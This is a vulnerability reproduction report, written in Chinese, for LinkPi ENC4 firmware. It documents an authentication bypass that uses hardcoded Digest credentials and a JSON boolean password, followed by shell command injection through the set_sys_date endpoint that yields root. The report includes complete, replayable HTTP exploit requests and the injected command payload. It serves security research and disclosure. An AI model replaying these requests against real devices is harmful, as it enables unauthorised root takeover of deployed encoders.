# VULN-lph-login-typejuggling-auth-bypass —— LinkPi ENC4 (SS528V100) 20260930 LPH 登录弱类型比较认证绕过（Digest 硬编码凭据 + `passwd=true` JSON 布尔绕过口令校验 → superadmin）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC4（SigmaStar SS528V100，aarch64），固件 build **20260930**
  （镜像 digest：`sha256:63211e5d9cbbd1061363c4e3ef610434c6fa87849c8a354d392dc55ae788ef86`）
- 组件：`/link/webflex/link/User/lph_login`（`Link\Api\User::lph_login`）、`/link/webflex/.htaccess`、`verify.php`
- 根因：
  - `lph_login()` 对请求 JSON 的 `passwd` 字段做弱类型比较（`==`/布尔上下文）而不是严格字符串比较：传 JSON 布尔 `true` 时与存储的 hash 比较为真，绕过口令。
  - Digest 认证凭据硬编码在 `verify.php`（`H-HASH`/`L-HASH`/`P-HASH`），任何客户端可用固定 Digest 头通过第一层。
- 触发：带 Digest 头 `POST /link/User/lph_login`，`user=superadmin`、`passwd=true`（JSON 布尔）→ 返回成功及 `Cookie`/`H-HASH`/`L-HASH`/`P-HASH`；用该会话访问 `System/get_ntpd` 200、`System/set_sys_date` 执行 `id` → root。
- 可观察现象（实测）：
  - 对照：无 Digest 头 → 401；Digest + 错误口令 → `用户名密码错误`；仅 Digest 调 `get_ntpd` → `请先登录`。
  - 触发：`passwd=true` 登录成功，返回会话；`/link/System/get_ntpd` 返回系统配置。
  - `System::set_sys_date` 注入 `id` 读回 `uid=0(root)`（证明认证绕过的后果）。
  - 容器内 `/proc/net/tcp` 显示非回环来源 192.168.65.1。
- 证据：`evidence/VULN-lph-login-typejuggling-auth-bypass.pcap`（120 帧，sha256 `afc2a53cd270dc633d9f4fd20097a5d1ce3013e950dd38ae5494c91393cbd878`）、`poc/VULN-lph-login-typejuggling-auth-bypass.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：无。默认 `/link/webflex/.htaccess` 为 LPH 认证模式 0（`verify=true&login=true`），Digest 校验与 `had_login()` 都启用。
- 不需要知道 admin/superadmin 口令；不需要会话；不依赖 `monitor.php` 的参数派发器缺陷（本条走完整带 gate 的 `/link/<Class>/<func>` 路由）。
- 以 superadmin 为目标（其默认哈希 `8136684ebace0b40094d37aecf66269f` 常见字典未命中）。
- 与已交付条目的关系：独立根因是认证逻辑本身；`System::set_sys_date` 的 exec 拼接在 `VULN-monitor-api-auth-bypass-rce` 已记为同一根因，本条只当作绕过后果证据。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc4-20260930.zip`（192,648,210 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc4-20260930.zip`）
  - zip sha256：`f4404a049c05318af44ac98a3f813df9ef59adc0034cebc22698b7ff52f44115`
  - 包内（`unzip -l`）除 `rootfs.ext4` 外还有 `kernel`（11,984,568 字节，sha256
    `fe2f2c6d9a82595f4436c639ceac771554336d886b0adf119866ed810d36dbdc`）、`u-boot.bin`
    （578,320 字节，sha256 `289381c25e55f736f3e68767badecd94b3fd02a040e2cde3454a3e375ac93c95`）、
    `record.ext4`（104,797,676 字节，sha256 `3e2e2b8bd76c19cc75bcf25b5643d9c8685adb18159fb4201ff854017d9b998d`）、
    `config`、`lcd.bin`、`logo.bin`、`logo.jpg`、`oled_update.bin`、`update.bin`、`update.jpg`
  - `rootfs.ext4`：392,808,408 字节，**Android sparse image v1.0**（magic `0xED26FF3A`），sha256
    `6e7d649300518a4f7fc7336d0f90694a5e0c272d2a9b6644485f0c5179bfbd2b`（块 4096 × 256000 块 → raw 1000 MiB）
  - 解 sparse：纯 Python 流式转换（`tools/sparse_to_raw.py`）→ raw ext4 1,048,576,000 字节，
    sha256 `4132f2dd61f02c60f8a8b93c55a49fc5ce6272f3fcc92cc968a255680eaeb3c3`
  - 抽文件：`debugfs -R "rdump /" <raw> <dir>`（e2fsprogs 1.47.4；macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - 架构：**aarch64**（`/lib` 下 glibc 2.29；`/link/bin/NetManager` 等为 ARM aarch64 ELF，
    `/bin/busybox` 为动态链接 aarch64）
  - Web 栈（厂商原样）：nginx 1.22.1 + nginx-http-flv-module 1.2.4（内部 8888 的 `/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`，built May 19 2023），php-fpm 8.0.28
    （`-R` root，127.0.0.1:9000），webroot `/link/webflex`，nginx `/config/` alias → `/link/config/`，
    `/RPC`…`/RPC9` 反代到 127.0.0.1:6001/6002/6003/6004/7010/7020/7030/7040/7050
- **镜像**：`linkpi-enc4-ss528:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:63211e5d9cbbd1061363c4e3ef610434c6fa87849c8a354d392dc55ae788ef86`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样文件（未替换厂商二进制/配置）；
    `docker run -itdP <image>` 契约：仅 EXPOSE 80/tcp，宿主机随机端口，入口/健康检查用
    `/hostbin/busybox`（aarch64 静态）。
  - 入口 `/entry.sh`（`/hostbin/busybox sh /entry.sh`）：
    1. 建厂商 `init/filesystem.sh` 会建的运行目录（`/tmp/log /tmp/snap /tmp/hls /var/run
       /var/log /var/empty /var/spool/cron/crontabs /root/usb /usr/nginx/logs /usr/php/run`）；
    2. `$QEMU /usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（与 `service.sh` 一致）；
    3. 厂商 `/usr/nginx/sbin/nginx` 与 `/usr/php/sbin/php-fpm` 均为 UPX 3.94 加壳，在本机
       （Apple-silicon macOS 的 linux/arm64 Docker VM）原生执行会 SIGILL，因此由
       `/qemu-aarch64-static` 运行。入口先把厂商 nginx 改名为 `nginx.vendor`，在
       `/usr/nginx/sbin/nginx` 放 3 行 shim（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.vendor "$@"`）
       —— 这样 PHP 里 `exec('/usr/nginx/sbin/nginx -p /usr/nginx -s reload')` 这类同架构 execve
       也会跑通（`VULN-relay-rtmpconf-execpull-rce` 依赖它）。厂商二进制本身未改；
    4. 起 nginx、轮询端口就绪后 `tail -f /dev/null`。
  - 健康检查 `/healthcheck.sh`（interval 5s，start-period 60s）：`/hostbin/busybox wget -S -O /dev/null
    http://127.0.0.1/login.php` 并要求响应行 `HTTP/1.1 200`（不是只看端口；`verify-image.sh` 实测：
    `/login.php` 200、9,132 字节、title `LinkPi`）。
  - 未启动的服务：vendor `/link/shell/init.sh` / `app.sh` 不在入口里跑（与 ENC1 / ENC4S 交付一致）。
    未启动的 vendor daemon 由 PoC 在容器内按 `init.sh` 的启动方式手工拉起（`docker exec -d … /link/bin/NetManager`）；
    依赖 `app.sh` / `gpio.sh` / `update.sh` 的条目（rtty/onvif/gpio/update），PoC 在写入配置后由容器内
    `docker exec`（或等待 watcher）执行对应脚本。
- **与 ENC4S（SS524V100，本交付的迁移来源）的差异**：
  1. 芯片不同：SS528V100 / aarch64 / glibc 2.29（ENC4S 为 SS524V100 / ARM32 EABI5 / uClibc）；
     rootfs 同为 Android sparse ext4、raw 1000 MiB；
  2. `/link/webflex`（78 个 PHP）、`/usr/nginx/conf/web.conf`、`/link/shell`（除 `cron.sh`、
     `init/chip.sh` 外）与 ENC4S **逐字节一致**（`/link/webflex/link/relay.php` md5
     `49679cccf6860c9d75e3e23e1c1381e7`）→ Web 层 20 条 VULN 根因原样存在；
  3. 板级配置：`hardware.json` fac=`ENC4_SS528`、model=`ENC4`、chip=`SS528V100`，4 路 HDMI 输入
     （HDMI-A..D），`gpio.type=sysfs`、`gpio.name=gpio25_1`、`gpio.index=201`、
     `gpio.mux=bspmm 0x010FF0048 0x1000`；`group.json` type=`ENC4SP`；`version.json`
     sys=`5.4.0 build 20260930`；
  4. BusyBox 同为 **v1.31.1**（SS528 构建 2023-01-30）——`tar` 拒绝 tar 里的 symlink 成员；
  5. `/link/bin/Monitor` 存在（`app.sh` 的 `mk_mon_monitor` 对 `SS528V100` 不跳过）→
     `VULN-jsonrpc-null-deref-dos` 可复现；
  6. 其余 daemon 集合：Encoder/Logger/Monitor/NetManager/OLED/PTZ/PortCtrl/Scriptor/TFT +
     mqtt/sls/frpc/rtc + avahi/dbus + onvif（onvif_srvd / wsdd）；
  7. rootfs 还带其它同芯片机型的 fac 目录（`/link/fac/{C528V100,ENC2_SS528,ENC2V3,ENC4_SS528,ENC4SP,ENC5V2,ENC8}`），
     同一 rootfs 包被 SS528 系列机型共用。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc4_ss528_20260930 linkpi-enc4-ss528:20260930
PORT=$(docker port linkpi_enc4_ss528_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-lph-login-typejuggling-auth-bypass.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-lph-login-typejuggling-auth-bypass \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 18 | `POST /link/User/lph_login` | 401 |  |
| 32 | `POST /link/User/lph_login` | 200 |  |
| 46 | `POST /link/User/lph_login` | 200 |  |
| 60 | `POST /link/System/get_ntpd` | 200 |  |
| 75 | `POST /link/System/get_ntpd` | 200 |  |
| 88 | `POST /link/System/set_sys_date` | 200 |  |
| 101 | `GET /config/LPHAUTH_RV_91144480de6189b0b5453236_bf867df9.txt` | 200 | 96 |
| 113 | `GET /config/LPHAUTH_RV_91144480de6189b0b5453236_bf867df9_src.txt` | 200 | 3600 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：`GET /dashboard.php` → 302

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-91144480de6189b0b5453236
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=b733cf5333b70b63f50c93bb2fb954e7; path=/
Location: /login.php
```

### 第 2 步：对照：`POST /link/User/lph_login` 不带 Digest 头 → 401

```http
POST /link/User/lph_login HTTP/1.1
Accept-Encoding: identity
Content-Length: 72
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-91144480de6189b0b5453236
Connection: close

{"username": "superadmin", "passwd": "008c5926ca861023c1d2a36653fd88e2"}
```

**关键响应**：

```http
HTTP/1.1 401 Unauthorized
Content-Type: application/json
Set-Cookie: PHPSESSID=49d72a1e68868d12442384b9056867e2; path=/

{
    "data": "",
    "status": "error",
    "msg": "认证失败"
}
```

### 第 3 步：对照：Digest（硬编码 `admin:admin`）+ 错误口令 → 200 `用户名密码错误`

```http
POST /link/User/lph_login HTTP/1.1
Accept-Encoding: identity
Content-Length: 54
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
Authorization: Digest username="admin", realm="lph_http", nonce="5f4e3d2c1b0a9988", uri="/link/User/lph_login", qop=auth, nc=00000001, cnonce="lpcnonce01", response="d16e142bbcdbb6c551f3232fa910ce5a"
X-Repro-Nonce: RV-91144480de6189b0b5453236
Connection: close

{"username": "superadmin", "passwd": "wrong-bf867df9"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=6637a4eeb90b61deae3031072dbcdcf2; path=/

{
    "data": "",
    "status": "error",
    "msg": "用户名密码错误"
}
```

### 第 4 步：触发：Digest + `{"username":"superadmin","passwd":true}`（JSON 布尔）→ 200 返回会话（`L-HASH`/`P-HASH`/`H-HASH` + `PHPSESSID`）

```http
POST /link/User/lph_login HTTP/1.1
Accept-Encoding: identity
Content-Length: 42
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
Authorization: Digest username="admin", realm="lph_http", nonce="5f4e3d2c1b0a9988", uri="/link/User/lph_login", qop=auth, nc=00000001, cnonce="lpcnonce01", response="d16e142bbcdbb6c551f3232fa910ce5a"
X-Repro-Nonce: RV-91144480de6189b0b5453236
Connection: close

{"username": "superadmin", "passwd": true}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=d0c304248b55df69eca4669885e18367; path=/

{
    "data": {
        "L-HASH": "9e6d4c125d9c59862a38fe4003ff9684b2f9d0c9",
        "P-HASH": "187e2db9432fbe131289b474c57797fb428c2f53",
        "H-HASH": "b6af301bafffeb61eb6996416753df38f0508ad8",
        "Cookie": "PHPSESSID=d0c304248b55df69eca4669885e18367"
    },
    "status": "success",
    "msg": "登录成功"
}
```

### 第 5 步：对照：仅 Digest 调 `/link/System/get_ntpd` → 200 `请先登录`（普通路由要求 API 会话）

```http
POST /link/System/get_ntpd HTTP/1.1
Accept-Encoding: identity
Content-Length: 2
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
Authorization: Digest username="admin", realm="lph_http", nonce="5f4e3d2c1b0a9988", uri="/link/System/get_ntpd", qop=auth, nc=00000001, cnonce="lpcnonce01", response="734d8e6f9b4dfb53ed90b3a555004a4f"
X-Repro-Nonce: RV-91144480de6189b0b5453236
Connection: close

{}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=cb76e62ef4abfc450e95725f1ba26e18; path=/

{
    "data": "",
    "status": "error",
    "msg": "请先登录"
}
```

### 第 6 步：利用：带伪造会话头调 `POST /link/System/set_sys_date` → 200 `success`（`sysDate` 注入 `; id >> …`）

```http
POST /link/System/set_sys_date HTTP/1.1
Accept-Encoding: identity
Content-Length: 312
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
Cookie: PHPSESSID=d0c304248b55df69eca4669885e18367
L-Hash: 9e6d4c125d9c59862a38fe4003ff9684b2f9d0c9
P-Hash: 187e2db9432fbe131289b474c57797fb428c2f53
H-Hash: b6af301bafffeb61eb6996416753df38f0508ad8
Authorization: Digest username="admin", realm="lph_http", nonce="5f4e3d2c1b0a9988", uri="/link/System/set_sys_date", qop=auth, nc=00000001, cnonce="lpcnonce01", response="f605942c2ad12426ec430e7cdd0c2ab6"
X-Repro-Nonce: RV-91144480de6189b0b5453236
Connection: close

{"sysDate": "2026/01/01/00:00:00; echo LPHAUTH_RV_91144480de6189b0b5453236_bf867df9 > /link/config/LPHAUTH_RV_91144480de6189b0b5453236_bf867df9.txt; id >> /link/config/LPHAUTH_RV_91144480de6189b0b5453236_bf867df9.txt; cat /proc/net/tcp > /link/config/LPHAUTH_RV_91144480de6189b0b5453236_bf867df9_src.txt; #/5/6"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "data": "",
    "status": "success",
    "msg": "执行完成"
}
```

### 第 7 步：读回：`GET /config/LPHAUTH_<nonce>_<rand>.txt` → `uid=0(root)`

```http
GET /config/LPHAUTH_RV_91144480de6189b0b5453236_bf867df9.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-91144480de6189b0b5453236
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

LPHAUTH_RV_91144480de6189b0b5453236_bf867df9
uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

### 第 8 步：来源：`GET /config/LPHAUTH_<nonce>_<rand>_src.txt`

```http
GET /config/LPHAUTH_RV_91144480de6189b0b5453236_bf867df9_src.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-91144480de6189b0b5453236
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
  12: 150011AC:0050 0141A8C0:8057 01 00000000:00000000 00:00000000 00000000     0        0 454356625 1 00000000cf9e787f 20 4 30 10 -1
  15: 0100007F:87D6 0100007F:2328 01 00000000:00000000 00:00000000 00000000     0        …
```

## 5. 判定依据（证据）

- `evidence/VULN-lph-login-typejuggling-auth-bypass.pcap`：**120 帧**；sha256 `afc2a53cd270dc633d9f4fd20097a5d1ce3013e950dd38ae5494c91393cbd878`
- nonce：`RV-91144480de6189b0b5453236`（MANIFEST 同名；PCAP 原始字节出现 **9** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57740`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php redirects to /login.php (session gate exists): HTTP 302 Location='/login.php'` |
| PASS | `control: POST /link/User/lph_login without Digest header -> 401: HTTP 401 body='{\n    "data": "",\n    "status": "error",\n    "msg": "认证失败"\n}'` |
| PASS | `control: Digest + wrong password for superadmin -> 用户名密码错误: HTTP 200 body='{\n    "data": "",\n    "status": "error",\n    "msg": "用户名密码错误"\n}'` |
| PASS | `trigger: Digest + passwd=true (JSON bool) logs in as superadmin without its password: HTTP 200 status=success=True keys=['Cookie', 'H-HASH', 'L-HASH', 'P-HASH']` |
| PASS | `control: POST /link/System/get_ntpd with Digest only -> 请先登录: HTTP 200 body='{\n    "data": "",\n    "status": "error",\n    "msg": "请先登录"\n}'` |
| PASS | `auth: forged session reaches authenticated Link\Api\System::get_ntpd: HTTP 200 body='{\n    "data": {\n        "enable": false,\n        "server": "ntp1.aliyun.com",\n        "interval": 5\n    },\n    "status": "success",\n    "msg": "执行完成"\n}'` |
| PASS | `impact: authenticated System::set_sys_date exec -> root uid readback: trigger HTTP 200 readback HTTP 200 body='LPHAUTH_RV_91144480de6189b0b5453236_bf867df9\nuid=0(root) gid=0(root) groups=0(root),1001(audio)'` |
| PASS | `source: request arrives from a non-loopback client (container /proc/net/tcp): native HTTP 200 established on :80 -> [('172.17.0.21', 80, '192.168.65.1', 32855)]` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；带命令注入或文件读回的条目在 §5 检查项里给出容器侧 `/proc/net/tcp` / PHP `REMOTE_ADDR` 读回（192.168.65.1，非回环）；纯配置变更的条目（如 developerconf 一条）无此读回。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可复核的现象（`/link/config/<probe>` 读回 `uid=0(root)`、webshell 回显，或触发前后响应体切换）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 改密后对 Digest 的实测（未做状态变更）。
- 其他 build。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-lph-login-typejuggling-auth-bypass.md`
